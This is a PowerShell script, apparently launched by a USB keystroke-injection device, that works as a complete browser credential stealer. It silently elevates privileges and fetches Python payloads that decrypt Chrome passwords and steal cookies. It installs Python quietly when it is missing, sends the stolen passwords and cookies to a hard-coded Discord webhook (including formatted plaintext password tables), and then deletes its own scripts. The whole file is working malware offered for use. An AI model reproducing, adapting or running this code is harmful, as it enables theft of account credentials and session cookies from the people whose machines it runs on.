# ============================================================
#  b_all.ps1 - merged payload: browser passwords + cookies
#  Repo: Azefayer/payloads_pass  (branch main, public)
#
#  One elevation, both harvesters, same webhook:
#    - decrypt_chrome_password.py -> browser_passwords.csv (+ readable rows)
#    - steal_cookies.py           -> cookies.txt (attachment) + summary
#  b.ps1 and b_cookies.ps1 stay untouched; this is the third,
#  merged Ducky entry.
#
#  Called from the Ducky Script via:
#    "iex (irm '<short>/b_all.ps1')"
#  -Raw / -NoElevate exist for local testing only.
# ============================================================
param(
    [string]$Raw = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main',
    [switch]$NoElevate
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}   # TLS 1.2

$Work    = Join-Path $env:TEMP 'bpcache'
$Out     = Join-Path $Work 'cookies'
$Txt     = Join-Path $Out 'cookies.txt'
$CookCsv = Join-Path $Out 'cookies.csv'
$PassCsv = Join-Path $env:TEMP 'browser_passwords.csv'
$Log     = Join-Path $Work 'all.log'
$Webhook = 'https://discord.com/api/webhooks/1553158762146041956/PGO6wrvCz1_pNBOuXiMfzRDLRXJyC-pBBneV1mmxEssVQV0LboI4uAyhxrBjr_FkT9nW'
$Elevate = -not $NoElevate      # one UAC prompt for both payloads

$env:PYTHONIOENCODING = 'utf-8'
New-Item -ItemType Directory -Force -Path $Work | Out-Null

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object -TypeName Security.Principal.WindowsPrincipal -ArgumentList $id).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

function New-Wc {
    $wc = New-Object Net.WebClient
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
    } catch {}
    return $wc
}

# Returns @('python.exe') or @('py.exe','-3'); empty if no working Python
# (guards against the Microsoft Store python.exe stub).
function Get-Launcher {
    $cands = @()
    $c = Get-Command python.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source) }
    $c = Get-Command py.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source, '-3') }
    foreach ($lc in $cands) {
        $exe = $lc[0]
        $pre = @()
        if ($lc.Count -gt 1) { $pre = $lc[1..($lc.Count - 1)] }
        $o = & $exe @pre -c "print(1)" 2>$null
        if ($LASTEXITCODE -eq 0 -and ("$o".Trim() -eq '1')) { return @($lc) }
    }
    return @()
}

function Send-Hook([string]$text) {
    try {
        $j = @{ content = $text } | ConvertTo-Json -Compress
        $bytes = [Text.Encoding]::UTF8.GetBytes($j)
        Invoke-RestMethod -Uri $Webhook -Method Post -Body $bytes `
            -ContentType 'application/json; charset=utf-8' | Out-Null
        "webhook: sent $($text.Length) chars" |
            Add-Content -Path $Log -ErrorAction SilentlyContinue
    } catch {
        "webhook: $($_.Exception.Message)" |
            Add-Content -Path $Log -ErrorAction SilentlyContinue
    }
    Start-Sleep -Milliseconds 450   # stay under the webhook rate limit
}

function Cut([string]$s, [int]$n) {
    if (-not $s) { return '' }
    if ($s.Length -gt $n) { return $s.Substring(0, $n - 1) + '~' }
    return $s
}

function Send-Attachment([string]$path) {
    if (-not (Test-Path $path)) { return }
    $curl = Join-Path $env:SystemRoot 'System32\curl.exe'
    if (Test-Path $curl) {
        $code = & $curl -s --max-time 60 --write-out '%{http_code}' -o NUL `
            -F "file=@$path" $Webhook 2>$null
        "exfil: $(Split-Path -Leaf $path) HTTP $code" |
            Add-Content -Path $Log -ErrorAction SilentlyContinue
    } else {
        try {
            $t = Get-Content $path -Raw
            if ($t.Length -gt 1900) { $t = $t.Substring(0, 1900) + "`n..." }
            Send-Hook $t
        } catch {}
    }
}

# --- one-time elevation (hidden child, same user) -------------
if ($Elevate -and -not (Test-Admin)) {
    $self = Join-Path $Work 'b_all.ps1'
    (New-Wc).DownloadString("$Raw/b_all.ps1") | Set-Content -Path $self -Encoding UTF8
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @(
        '-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass',
        '-File', ('"' + $self + '"'), '-Raw', ('"' + $Raw + '"'))
    exit
}

# --- fetch the python payloads --------------------------------
$PyPass = Join-Path $Work 'bp.py'
$PyCook = Join-Path $Work 'sc.py'
$wc = New-Wc
$wc.DownloadFile("$Raw/decrypt_chrome_password.py", $PyPass)
$wc.DownloadFile("$Raw/steal_cookies.py", $PyCook)

# --- Python: reuse, else silent per-machine install -----------
$cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
if ($cmd.Count -eq 0) {
    $inst = Join-Path $Work 'pysetup.exe'
    (New-Wc).DownloadFile(
        'https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe', $inst)
    Start-Process $inst -Wait -ArgumentList '/quiet', 'InstallAllUsers=1',
        'PrependPath=1', 'Include_pip=1', 'Include_launcher=1'
    $env:Path = [Environment]::GetEnvironmentVariable('Path', 'Machine') + ';' +
                [Environment]::GetEnvironmentVariable('Path', 'User')
    $cmd = @(Get-Launcher)
}
if ($cmd.Count -eq 0) { exit }

$exe = $cmd[0]
$pre = @()
if ($cmd.Count -gt 1) { $pre = $cmd[1..($cmd.Count - 1)] }

# --- dependencies (silent, wheels only) -----------------------
& $exe @pre -c "import win32crypt, Cryptodome" 2>$null | Out-Null
if ($LASTEXITCODE -ne 0) {
    & $exe @pre -m pip --version 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { & $exe @pre -m ensurepip --upgrade 2>$null | Out-Null }
    & $exe @pre -m pip install --quiet --disable-pip-version-check --no-input `
        --only-binary :all: pywin32 pycryptodomex 2>$null | Out-Null
}

# --- run 1: passwords -----------------------------------------
& $exe @pre $PyPass $PassCsv *> $Log

# --- run 2: cookies (append to the same log) ------------------
& $exe @pre $PyCook --out $Out *>> $Log

# --- exfil 1: passwords CSV + readable columns ----------------
if ($Webhook -and (Test-Path $PassCsv)) {
    Send-Attachment $PassCsv
    try {
        $rows = @(Import-Csv -Path $PassCsv)
        $summary = ($rows | Group-Object browser |
                    ForEach-Object { "$($_.Name): $($_.Count)" }) -join ' | '
        Send-Hook ("**{0} identifiant(s)** - {1}" -f $rows.Count, $summary)

        $fence = [string][char]96 + [char]96 + [char]96
        $fmt = '{0,-7} {1,-38} {2,-24} {3}'
        $header = $fence + "text`n" + ($fmt -f 'BROWSER', 'URL', 'USER', 'PASSWORD')

        foreach ($g in ($rows | Group-Object browser)) {
            $buf = @()
            $size = $header.Length + 4
            foreach ($r in $g.Group) {
                $line = $fmt -f (Cut $r.browser 7), (Cut $r.url 38), `
                               (Cut $r.username 24), (Cut $r.password 30)
                if ($size + $line.Length + 1 -gt 1900 -and $buf.Count) {
                    Send-Hook ($header + "`n" + ($buf -join "`n") + "`n" + $fence)
                    $buf = @()
                    $size = $header.Length + 4
                }
                $buf += $line
                $size += $line.Length + 1
            }
            if ($buf.Count) {
                Send-Hook ($header + "`n" + ($buf -join "`n") + "`n" + $fence)
            }
        }
    } catch {}
}

# --- exfil 2: cookies.txt attachment + readable summary -------
if ($Webhook -and (Test-Path $Txt)) {
    Send-Attachment $Txt
    try {
        $rows = @(Import-Csv -Path $CookCsv)
        $byBrowser = ($rows | Group-Object browser |
                      ForEach-Object { "$($_.Name): $($_.Count)" }) -join ' | '
        $empty = @($rows | Where-Object { -not $_.value }).Count
        $ko = [math]::Round((Get-Item $Txt).Length / 1KB)
        $head = "**{0} cookie(s)** ({1} Ko) - {2}" -f $rows.Count, $ko, $byBrowser
        if ($empty) { $head += " - $empty valeur(s) vide(s)" }
        Send-Hook $head

        $hosts = ($rows | Group-Object host | Sort-Object Count -Descending |
                  Select-Object -First 8 |
                  ForEach-Object { "$($_.Name) ($($_.Count))" }) -join ' | '
        if ($hosts) { Send-Hook ("**Top hôtes** - " + $hosts) }
    } catch {}
}

# --- tidy up (exports + log stay, scripts go) -----------------
@($PyPass, $PyCook, $inst, (Join-Path $Work 'b_all.ps1')) |
    Where-Object { $_ -and (Test-Path $_) } |
    Remove-Item -Force -ErrorAction SilentlyContinue
